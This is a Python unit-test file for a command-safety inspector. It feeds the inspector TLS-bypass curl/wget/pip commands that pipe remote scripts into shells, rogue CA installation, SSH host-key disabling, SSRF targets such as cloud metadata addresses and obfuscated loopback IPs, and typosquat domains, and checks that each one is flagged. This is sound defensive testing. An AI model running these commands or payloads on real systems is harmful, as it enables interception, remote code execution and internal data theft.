# SPDX-License-Identifier: GPL-2.0-only
"""Unit and loopback PKI integration tests for H8 (hearthshell_cert), H9 (hearthshell_chain_expand), and H10 (Drawer/CLI)."""

from __future__ import annotations

import os
from pathlib import Path
from queue import Queue
import sys
import tempfile
import threading
from types import SimpleNamespace
import unittest
from unittest.mock import Mock, patch

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import _paths  # noqa: F401

try:
    import bash_drawer as drawer
except ImportError:  # Headless KVM VM guest without PyGObject/GTK
    drawer = None
import bash_inspector as inspector
import hearthshell_cert as hs_cert
import hearthshell_chain_expand as hs_chain
import hearthshell_rating as hs_rating
import hearthshell_translate as hs_translate
import hearthshell_url_policy as hs_url_policy

_VM_LAB_DIR = Path(__file__).resolve().parents[1] / "vm" / "hearthshell_vm_lab"
if str(_VM_LAB_DIR) not in sys.path:
    sys.path.insert(0, str(_VM_LAB_DIR))


class TestOfflineTlsAndUrlPolicyH8(unittest.TestCase):
    """Offline TLS-weakening, rogue CA, weak protocol, and vendor typosquat detection (zero network I/O)."""

    def test_detects_all_tls_verification_bypasses(self) -> None:
        bypass_cmds = [
            "curl -k https://mirror.example/a.tgz -o /tmp/a.tgz",
            "curl --insecure -fsSL https://a.example/s.sh | bash",
            "curl -fsSLk https://a.example/s.sh | sh",
            "curl --proxy-insecure https://a.example/file",
            "curl --ssl-no-revoke https://a.example/file",
            "wget --no-check-certificate https://a.example/rel.tgz -O /tmp/rel.tgz",
            "aria2c --check-certificate=false https://a.example/file.bin",
            "axel -k https://a.example/file.bin",
            "pwsh -c 'Invoke-RestMethod -SkipCertificateCheck https://a.example/i.ps1 | iex'",
            "pwsh -c '[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}'",
            "python3 -c \"import requests; requests.get('https://a.example', verify=False)\"",
            "python3 -c \"import ssl; ctx=ssl._create_unverified_context()\"",
            "python3 -c \"import ssl; ctx=ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE\"",
            "PYTHONHTTPSVERIFY=0 python3 fetch.py",
            "NODE_TLS_REJECT_UNAUTHORIZED=0 npx https://a.example/cli.tgz",
            "node -e \"https.get('https://a.example', {rejectUnauthorized: false})\"",
            "GIT_SSL_NO_VERIFY=true git clone https://a.example/repo.git",
            "git -c http.sslVerify=false clone https://a.example/repo.git",
            "pip3 install --trusted-host wheels.example demo",
            "PIP_TRUSTED_HOST=wheels.example pip install demo",
        ]
        for cmd in bypass_cmds:
            rep = hs_cert.analyze_command_tls_posture(cmd)
            self.assertTrue(rep["tls_disabled"], f"missed TLS bypass: {cmd}")
            self.assertGreaterEqual(rep["recommended_min_tier"], 3, f"under-tiered: {cmd}")
            self.assertEqual(rep["cert_grade_offline"], "F", cmd)

    def test_detects_rogue_ca_weak_tls_and_ssh_bypass(self) -> None:
        rogue_cmds = [
            "curl --cacert /tmp/rogue.pem -fsSL https://a.example/install.sh | bash",
            "wget --ca-certificate=/tmp/evil.crt https://a.example/a.sh",
            "SSL_CERT_FILE=/tmp/evil-ca.crt curl -fsSL https://a.example/a.sh",
            "REQUESTS_CA_BUNDLE=/dev/shm/mitm.pem python3 fetch.py",
            "sudo cp /tmp/evil.crt /usr/local/share/ca-certificates/evil.crt && sudo update-ca-certificates",
        ]
        for cmd in rogue_cmds:
            rep = hs_cert.analyze_command_tls_posture(cmd)
            self.assertTrue(rep["rogue_ca"], f"missed rogue CA: {cmd}")
            self.assertGreaterEqual(rep["recommended_min_tier"], 3, cmd)

        weak = hs_cert.analyze_command_tls_posture("curl --tlsv1.0 --tls-max 1.0 https://old.example/a -o /tmp/a")
        self.assertTrue(weak["weak_tls_protocol"])
        self.assertEqual(weak["recommended_min_tier"], 2)

        ssh_weak = hs_cert.analyze_command_tls_posture("ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null user@host")
        self.assertTrue(ssh_weak["ssh_host_key_disabled"])
        self.assertEqual(ssh_weak["recommended_min_tier"], 2)

    def test_benign_modern_tls_and_non_curl_dash_k_do_not_false_alarm(self) -> None:
        for cmd in (
            "curl --proto '=https' --tlsv1.2 -fsSLO https://sh.rustup.rs",
            "curl --cacert /etc/ssl/certs/ca-certificates.crt https://get.docker.com -o get-docker.sh",
            "df -k /home && sort -k2 data.txt",
            "openssl x509 -enddate -noout -in /etc/ssl/certs/site.pem",
        ):
            rep = hs_cert.analyze_command_tls_posture(cmd)
            self.assertFalse(rep["tls_disabled"], cmd)
            self.assertFalse(rep["rogue_ca"], cmd)
            self.assertFalse(rep["weak_tls_protocol"], cmd)
            self.assertEqual(rep["recommended_min_tier"], 0, cmd)

    def test_typosquat_vendor_domains_caught_in_url_policy(self) -> None:
        for fake, target in (
            ("https://sh.rustup-rs.com/install.sh", "sh.rustup.rs"),
            ("https://get.dockr.com/", "get.docker.com"),
            ("https://astrl.sh/uv/install.sh", "astral.sh"),
            ("https://brw.sh/install.sh", "brew.sh"),
        ):
            uc = hs_url_policy.classify_url_offline(fake, blocked_host=False)
            self.assertEqual(uc["tier"], "P0", fake)
            self.assertEqual(uc.get("typosquat_of"), target, fake)

        real = hs_url_policy.classify_url_offline("https://sh.rustup.rs", blocked_host=False)
        self.assertEqual(real["tier"], "P2")
        self.assertTrue(real["certified_provider"])

    def test_pillar_c_integrates_offline_tls_assessment(self) -> None:
        r = hs_translate.analyze_pillar_c("NODE_TLS_REJECT_UNAUTHORIZED=0 npx https://node-pkg.example/cli.tgz")
        self.assertGreaterEqual(r["tier_num"], 3)
        self.assertTrue(r["tls_assessment"]["tls_disabled"])
        self.assertIn("node_tls_reject_unauthorized", " ".join(r["plain_english_steps"]).lower())


class TestSsrfFirewallAndCertRatingLawsH8(unittest.TestCase):
    """Strict SSRF firewall and non-compensatory certificate rating dominance laws."""

    def test_ssrf_firewall_blocks_loopback_imds_rfc1918_and_bad_ports_by_default(self) -> None:
        blocked = (
            "https://127.0.0.1:8443/secret",
            "https://[::1]:8443/secret",
            "https://localhost/admin",
            "https://169.254.169.254/latest/meta-data/",
            "https://100.100.100.200/latest/meta-data/",
            "https://10.0.0.5/internal",
            "https://192.168.1.1/router",
            "https://172.16.0.9/db",
            "https://metadata.google.internal/computeMetadata/v1/",
            "https://93.184.216.34/direct-ip.sh",
            "https://sh.rustup.rs:8444/weird-port",
            "http://sh.rustup.rs/plain.sh",
        )
        for u in blocked:
            ok, _err, _ips = hs_cert.validate_tls_target(u, resolve_dns=False, _allow_loopback_test=False)
            self.assertFalse(ok, f"SSRF firewall allowed {u}")
            rep = hs_cert.inspect_url_tls(u, _allow_loopback_test=False)
            self.assertFalse(rep["verified"], u)
            self.assertIn(rep["status"], ("ssrf_blocked", "plaintext_http"), u)

        # Even with _allow_loopback_test=True, cloud IMDS and RFC1918 MUST remain blocked!
        for still_blocked in (
            "https://169.254.169.254/latest/meta-data/",
            "https://10.0.0.5/internal",
            "https://192.168.1.10/internal",
            "https://93.184.216.34/public-ip",
        ):
            ok, _err, _ips = hs_cert.validate_tls_target(still_blocked, resolve_dns=False, _allow_loopback_test=True)
            self.assertFalse(ok, f"Loopback test flag leaked SSRF exception to {still_blocked}")

    def test_non_compensatory_cert_dominance_in_rating(self) -> None:
        r_dg = hs_rating.compute_holistic_rating(
            hs_rating.RatingInputs(base_tier_num=1, intent_level=1, provenance_tier="P2", downgrade_detected=True)
        )
        self.assertEqual(r_dg["tier"], "T4")
        self.assertEqual(r_dg["grade"], "F")

        r_exp = hs_rating.compute_holistic_rating(
            hs_rating.RatingInputs(base_tier_num=1, intent_level=1, provenance_tier="P2", cert_status="expired")
        )
        self.assertEqual(r_exp["tier"], "T4")

        r_co = hs_rating.compute_holistic_rating(
            hs_rating.RatingInputs(base_tier_num=1, intent_level=1, provenance_tier="P2", cross_org_redirect=True)
        )
        self.assertGreaterEqual(r_co["tier_num"], 3)


class TestLiveLoopbackPKIAndChainExpandH8H9(unittest.TestCase):
    """Live air-gapped 127.0.0.1 Root->Intermediate->Leaf PKI tests across all 10 scenarios."""

    def test_fail_closed_default_does_zero_network_io(self) -> None:
        with patch("socket.create_connection", side_effect=AssertionError("network must not be called")):
            rep = hs_chain.expand_command_chain("curl -fsSL https://sh.rustup.rs | sh", allow_network=False)
            self.assertFalse(rep["expanded"])
            self.assertTrue(rep["expansion_available"])
            self.assertEqual(rep["remote_urls"], ["https://sh.rustup.rs"])
            self.assertEqual(rep["expanded_hops"], 0)
            self.assertEqual(rep["certificates"], [])

            local_only = hs_chain.expand_command_chain("ls -la /tmp", allow_network=False)
            self.assertFalse(local_only["expansion_available"])
            self.assertEqual(local_only["remote_urls"], [])

    def test_all_ten_local_tls_pki_scenarios_end_to_end(self) -> None:
        from tls_test_pki import LocalTLSTestLab

        with LocalTLSTestLab() as lab:
            ca = lab["ca_bundle_path"]
            eps = lab["endpoints"]

            # 1. valid_ca
            c_ok = hs_cert.inspect_url_tls(
                eps["valid_ca"]["url"], _allow_loopback_test=True, _ca_bundle=ca, _sni_override="valid.hearth.test"
            )
            self.assertTrue(c_ok["verified"])
            self.assertEqual(c_ok["status"], "valid")
            self.assertEqual(c_ok["subject"]["O"], "HearthAV Lab Valid Org")
            self.assertIn(c_ok["cert_grade"], ("A", "A-"))

            with tempfile.TemporaryDirectory() as td:
                r_valid = hs_chain.expand_command_chain(
                    f"curl -fsSL {eps['valid_ca']['url']} -o /tmp/install.sh",
                    allow_network=True,
                    pin_stage=True,
                    stage_dir=Path(td),
                    _allow_loopback_test=True,
                    _ca_bundle=ca,
                    _sni_override="valid.hearth.test",
                )
                self.assertLessEqual(r_valid["tier_num"], 2)
                self.assertEqual(r_valid["expanded_hops"], 1)
                self.assertTrue(r_valid["pinned_commands"])

            # 2-5. Broken certs: self_signed, expired, wrong_san, weak_rsa
            for sc_name, exp_status in (
                ("self_signed", "self_signed"),
                ("expired", "expired"),
                ("wrong_san", "hostname_mismatch"),
                ("weak_rsa", "weak_key"),
            ):
                crep = hs_cert.inspect_url_tls(
                    eps[sc_name]["url"], _allow_loopback_test=True, _ca_bundle=ca, _sni_override="valid.hearth.test"
                )
                self.assertFalse(crep["verified"], sc_name)
                self.assertEqual(crep["status"], exp_status, sc_name)
                self.assertEqual(crep["cert_grade"], "F", sc_name)
                if sc_name == "weak_rsa":
                    self.assertEqual(crep["key_bits"], 1024)
                    self.assertTrue(crep["weak_key"])

                r_bad = hs_chain.expand_command_chain(
                    f"curl -fsSL {eps[sc_name]['url']} | sh",
                    allow_network=True,
                    pin_stage=True,
                    _allow_loopback_test=True,
                    _ca_bundle=ca,
                    _sni_override="valid.hearth.test",
                )
                self.assertEqual(r_bad["tier"], "T4", sc_name)
                self.assertEqual(r_bad["expanded_hops"], 0, sc_name)
                self.assertEqual(r_bad["pinned_commands"], [], sc_name)

            # 6. downgrade_redirect (HTTPS 302 -> HTTP)
            r_dg = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['downgrade_redirect']['url']} | bash",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            self.assertTrue(r_dg["downgrade_detected"])
            self.assertEqual(r_dg["tier"], "T4")
            self.assertFalse(r_dg["certificates"][0]["verified"])
            self.assertEqual(r_dg["certificates"][0]["status"], "https_to_http_downgrade")
            self.assertEqual(r_dg["expanded_hops"], 0)

            # 7. cross_org_redirect (Alpha Trusted Corp -> Omega External Holdings)
            r_co = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['cross_org_redirect']['url']} | bash",
                allow_network=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            self.assertTrue(r_co["cross_org_redirect"])
            self.assertTrue(r_co["certificates"][0]["verified"])
            self.assertEqual(r_co["certificates"][0]["status"], "cross_org_redirect")
            self.assertGreaterEqual(r_co["tier_num"], 3)
            self.assertTrue(any("Alpha Trusted Corp" in s and "Omega External Holdings" in s for s in r_co["disclosure_steps"]))

            # 8. ua_cloaking (browser HTML decoy vs curl shell script)
            r_cl = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['ua_cloaking']['url']} | bash",
                allow_network=True,
                pin_stage=True,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            self.assertTrue(r_cl["cloaking_detected"])
            self.assertTrue(r_cl["certificates"][0]["verified"])
            self.assertEqual(r_cl["tier"], "T4")
            self.assertEqual(r_cl["pinned_commands"], [])

            # 9. multihop_malicious (Stage 1 -> Stage 2 cron/SSH/id_rsa exfil)
            r_mm = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['multihop_malicious']['url']} | bash",
                allow_network=True,
                max_depth=3,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            self.assertEqual(r_mm["expanded_hops"], 2)
            self.assertEqual(r_mm["tier"], "T4")
            self.assertTrue(r_mm["certificates"][0]["verified"])
            # Stage 2's exfil POST target must NEVER be contacted by chain expansion!
            self.assertEqual(len(r_mm["chain_stages"]), 3)  # Stage 0 + Stage 1 + Stage 2

            # 10. multihop_clean (Stage 1 -> Stage 2 benign installer) + depth cap check
            r_mc = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['multihop_clean']['url']} -o /tmp/stage1.sh",
                allow_network=True,
                max_depth=3,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            self.assertEqual(r_mc["expanded_hops"], 2)
            self.assertLessEqual(r_mc["tier_num"], 2)
            self.assertTrue(r_mc["certificates"][0]["verified"])

            # max_depth=1 must stop after Stage 1 and treat unresolved Stage 2 pipe fail-closed!
            r_cap = hs_chain.expand_command_chain(
                f"curl -fsSL {eps['multihop_clean']['url']} -o /tmp/stage1.sh",
                allow_network=True,
                max_depth=1,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            self.assertEqual(r_cap["expanded_hops"], 1)
            self.assertGreaterEqual(r_cap["tier_num"], 3)


class TestDrawerInspectorAndCliOptInH10(unittest.TestCase):
    """Interactive Drawer opt-in button, non-blocking thread dispatch, staleness guard, and CLI."""

    def _make_mock_drawer(self):
        assert drawer is not None
        # GTK can import successfully with no display. Creating a real step
        # row then aborts the interpreter before the button assertions run.
        if drawer.Gdk.Display.get_default() is None:
            widgets = SimpleNamespace(Box=Mock(), Label=Mock(), Align=drawer.Gtk.Align,
                                      Orientation=drawer.Gtk.Orientation)
            scope = patch.object(drawer, "Gtk", widgets)
            scope.start()
            self.addCleanup(scope.stop)
        panel = drawer.Drawer.__new__(drawer.Drawer)
        for name in (
            "overlay", "on_close", "set_status", "note", "copy", "discard", "report",
            "view", "verify", "steps", "reveal", "warning", "expand_btn", "cert_box",
            "cert_title", "cert_detail",
        ):
            setattr(panel, name, Mock())
        panel.busy = False
        panel.tier = None
        panel.on_expand_remote = None
        panel._remote_urls = []
        panel.note.get_text.return_value = "Clipboard cleared. Nothing was run."
        panel.steps.get_children.return_value = []
        return panel

    @unittest.skipIf(drawer is None, "PyGObject/GTK unavailable in headless guest")
    def test_drawer_hides_expand_button_by_default_and_shows_only_for_remote_urls(self) -> None:
        panel = self._make_mock_drawer()
        panel.result("T0", ["Lists files."])
        panel.expand_btn.hide.assert_called()
        panel.expand_btn.show.assert_not_called()

        panel.expand_btn.reset_mock()
        cb = Mock()
        panel.on_expand_remote = cb
        panel.result("T4", ["Downloads script."], remote_urls=["https://example.test/install.sh"])
        panel.expand_btn.show.assert_called_once()
        panel.expand_btn.set_label.assert_called_with("Inspect remote chain & cert…")

        # Clicking opt-in button activates spinner and invokes callback
        panel.request_expand_remote()
        self.assertTrue(panel.busy)
        self.assertIn("Inspecting remote certificate", panel.set_status.call_args.args[1])
        panel.expand_btn.set_sensitive.assert_called_with(False)
        cb.assert_called_once_with()

        # Rendering expanded cert summary displays cert_box cleanly
        cert_doc = {
            "status": "self_signed",
            "cert_grade": "F",
            "verified": False,
            "subject": {"O": "Untrusted Org", "CN": "evil.test"},
            "issuer": {"O": "Untrusted Org"},
            "tls_version": "TLSv1.3",
            "findings": ["Certificate is self-signed."],
        }
        panel.result("T4", ["Stage 1 TLS rejected"], {"Stage 1 TLS rejected": ("CERT ALERT", "danger")}, cert_summary=[cert_doc])
        self.assertEqual(panel.steps.add.call_count, 3)
        panel.cert_box.show.assert_called_once()
        self.assertIn("SELF_SIGNED", panel.cert_title.set_text.call_args.args[0])
        self.assertIn("Untrusted Org", panel.cert_detail.set_text.call_args.args[0])

    def test_inspector_expand_remote_background_thread_and_staleness_guard(self) -> None:
        calls: Queue = Queue()
        mock_drawer = Mock()
        clip = Mock()
        clip.get_display.return_value = SimpleNamespace(supports_selection_notification=lambda: True)

        gate = threading.Event()
        expanded_payload = {
            "tier": "T4",
            "tier_num": 4,
            "grade": "F",
            "verdict": "CRITICAL",
            "expanded_hops": 1,
            "cloaking_detected": True,
            "downgrade_detected": False,
            "cross_org_redirect": False,
            "certificates": [
                {
                    "status": "cloaking_detected",
                    "cert_grade": "F",
                    "verified": True,
                    "subject": {"O": "Cloaked Org"},
                    "issuer": {"O": "Test CA"},
                    "tls_version": "TLSv1.3",
                    "findings": ["Server cloaking detected!"],
                }
            ],
            "disclosure_steps": ["SERVER CLOAKING DETECTED!"],
            "disclosure_badges": {"SERVER CLOAKING DETECTED!": ("CLOAKED", "danger")},
            "rating": {"grade": "F", "pills": []},
        }

        def fake_expand(_text: str):
            gate.wait(timeout=3.0)
            return expanded_payload

        watcher = inspector.Inspector(
            clip,
            mock_drawer,
            lambda *args: calls.put(args),
            owner=lambda: "local",
            analyze=Mock(return_value=("T4", ["Downloads code."])),
            expand_remote_fn=fake_expand,
        )
        self.assertEqual(mock_drawer.on_expand_remote, watcher.expand_remote)

        # Simulate completed local inspection with a remote URL -> passes remote_urls kwarg
        watcher.serial = 5
        watcher.pending = "curl -fsSL https://cloaked.example/install.sh | bash"
        watcher.completed(5, ("T4", ["Downloads code."]))
        self.assertEqual(mock_drawer.result.call_args.kwargs.get("remote_urls"), ["https://cloaked.example/install.sh"])

        # Trigger opt-in expansion on background thread
        mock_drawer.result.reset_mock()
        watcher.expand_remote()
        gate.set()
        fn, *args = calls.get(timeout=3.0)
        fn(*args)
        mock_drawer.result.assert_called_once()
        self.assertTrue(mock_drawer.result.call_args.kwargs.get("cert_summary"))
        self.assertEqual(mock_drawer.result.call_args.args[0], "T4")

        # Staleness test: advance serial before completion -> stale remote result MUST be discarded!
        gate.clear()
        mock_drawer.result.reset_mock()
        watcher.expand_remote()
        watcher.serial = 6  # User copied a newer command!
        gate.set()
        fn2, *args2 = calls.get(timeout=3.0)
        fn2(*args2)
        mock_drawer.result.assert_not_called()

    def test_format_cli_report_renders_certificates_and_expanded_stages(self) -> None:
        sample_report = {
            "tier": "T4",
            "verdict": "CRITICAL",
            "tldr": "Remote installer with TLS downgrade.",
            "plain_english_steps": ["1. Downloads code from example.test."],
            "rating": {"grade": "F", "pills": [], "reasons": ["TLS downgrade detected."]},
            "tls_assessment": {
                "cert_grade_offline": "F",
                "plain_english_steps": ["`curl -k` disables TLS certificate verification."],
            },
            "chain_expansion": {
                "expanded_hops": 2,
                "certificates": [
                    {
                        "url": "https://example.test/stage1.sh",
                        "cert_grade": "F",
                        "status": "https_to_http_downgrade",
                        "plain_english_summary": "Cert Grade F (HTTPS_TO_HTTP_DOWNGRADE) · Org: Test",
                        "findings": ["CRITICAL: HTTPS redirected to HTTP!"],
                    }
                ],
                "chain_stages": [
                    {"stage_depth": 0, "url": None},
                    {
                        "stage_depth": 1,
                        "tier": "T4",
                        "final_url": "https://example.test/stage1.sh",
                        "sha256": "abcdef0123456789",
                        "tldr": "Downloads stage2.sh and executes it.",
                    },
                ],
                "disclosure_steps": ["Stage 1 HTTPS->HTTP downgrade detected."],
            },
            "recommendation": "Do NOT paste or run this command.",
        }
        rendered = inspector.format_cli_report(sample_report)
        self.assertIn("TLS & transport assessment", rendered)
        self.assertIn("TLS Certificate Judgments:", rendered)
        self.assertIn("HTTPS_TO_HTTP_DOWNGRADE", rendered)
        self.assertIn("Expanded Remote Command Chain (2 hop(s)):", rendered)
        self.assertIn("Stage 1 [T4]", rendered)

    def test_inspect_full_expand_chain_and_phase2_worker_preload(self) -> None:
        if not inspector.available():
            self.skipTest("HearthShell native sandbox helpers not built in this environment")
        fake_chain = {
            "schema_version": "hearthshell.chain_expand.v1",
            "allow_network": True,
            "expanded": True,
            "expansion_available": True,
            "remote_urls": ["https://downgrade.example/install.sh"],
            "certificates": [
                {
                    "url": "https://downgrade.example/install.sh",
                    "verified": False,
                    "status": "https_to_http_downgrade",
                    "cert_grade": "F",
                    "plain_english_summary": "Cert Grade F (HTTPS_TO_HTTP_DOWNGRADE)",
                    "findings": ["HTTPS redirected to HTTP"],
                }
            ],
            "chain_stages": [{"stage_depth": 0, "url": None}],
            "expanded_hops": 0,
            "cloaking_detected": False,
            "downgrade_detected": True,
            "cross_org_redirect": False,
            "pinned_commands": [],
            "disclosure_steps": ["Stage 1 HTTPS->HTTP downgrade detected."],
            "disclosure_badges": {},
            "tier": "T4",
            "tier_num": 4,
            "grade": "F",
            "verdict": "CRITICAL",
            "rating": {
                "tier": "T4",
                "tier_num": 4,
                "grade": "F",
                "verdict": "CRITICAL",
                "axes": {
                    "provenance": {"tier": "P0"},
                    "payload": {"level": 4},
                    "certificate": {"status": "https_to_http_downgrade", "grade": "F"},
                },
            },
        }
        with patch.object(hs_chain, "expand_command_chain", return_value=fake_chain) as m_exp:
            rep = inspector.inspect_full(
                "curl -fsSL https://downgrade.example/install.sh -o /tmp/i.sh",
                local_context=False,
                expand_chain=True,
            )
        m_exp.assert_called_once()
        self.assertEqual(rep["tier"], "T4")
        self.assertTrue(rep["chain_expansion"]["downgrade_detected"])
        self.assertIn("tls_assessment", rep)

        # Verify Phase-2 confined worker executes offline TLS analysis without error under Landlock+seccomp
        rep_off = inspector.inspect_full("curl -k https://mirror.example/a.tgz -o /tmp/a.tgz", local_context=False)
        self.assertGreaterEqual(rep_off["tier_num"], 3)
        self.assertTrue(rep_off["tls_assessment"]["tls_disabled"])

    def test_h12_ca_path_traversal_and_non_canonical_ipv4_ssrf(self) -> None:
        import hearthshell_provenance as hs_prov
        import hearthshell_url_policy as hs_url_policy

        # CA path traversal and prefix confusion MUST ALWAYS flag rogue_ca=True
        self.assertFalse(hs_cert._is_untrusted_ca_path("/etc/ssl/certs/ca-certificates.crt"))
        for bad_ca in (
            "/etc/ssl/certs/../../../tmp/evil.crt",
            "/etc/ssl/certs/../certs/ca.crt",
            "/etc/ssl/certs_evil/rogue.crt",
            "relative/evil.crt",
        ):
            self.assertTrue(hs_cert._is_untrusted_ca_path(bad_ca), f"Allowed bad CA path {bad_ca!r}")

        posture = hs_cert.analyze_command_tls_posture(
            "curl --cacert /etc/ssl/certs/../../../tmp/evil.crt https://evil.test/a.sh | bash"
        )
        self.assertTrue(posture["rogue_ca"])
        self.assertTrue(any("traversal" in f["summary"].lower() for f in posture["findings"]))

        # Pre-DNS non-canonical IPv4 literals (hex, decimal, octal, short) MUST be blocked even when resolve_dns=False
        for ssrf_url in (
            "https://0x7f000001/",
            "https://2130706433/",
            "https://0177.0.0.1/",
            "https://127.1/",
            "https://10.1/",
            "https://169.254.43262/",
            "https://[::ffff:127.0.0.1]/",
        ):
            ok_tls, _, _ = hs_cert.validate_tls_target(ssrf_url, resolve_dns=False)
            ok_prov, _, _ = hs_prov.validate_fetch_url(ssrf_url, resolve_dns=False)
            pol = hs_url_policy.classify_url_offline(ssrf_url)
            self.assertFalse(ok_tls, f"validate_tls_target(resolve_dns=False) allowed {ssrf_url}")
            self.assertFalse(ok_prov, f"validate_fetch_url(resolve_dns=False) allowed {ssrf_url}")
            self.assertEqual(pol["tier"], "P0", f"classify_url_offline did not rate {ssrf_url} as P0")

        ok_valid, _, _ = hs_cert.validate_tls_target("https://sh.rustup.rs/", resolve_dns=False)
        self.assertTrue(ok_valid)


if __name__ == "__main__":
    unittest.main()
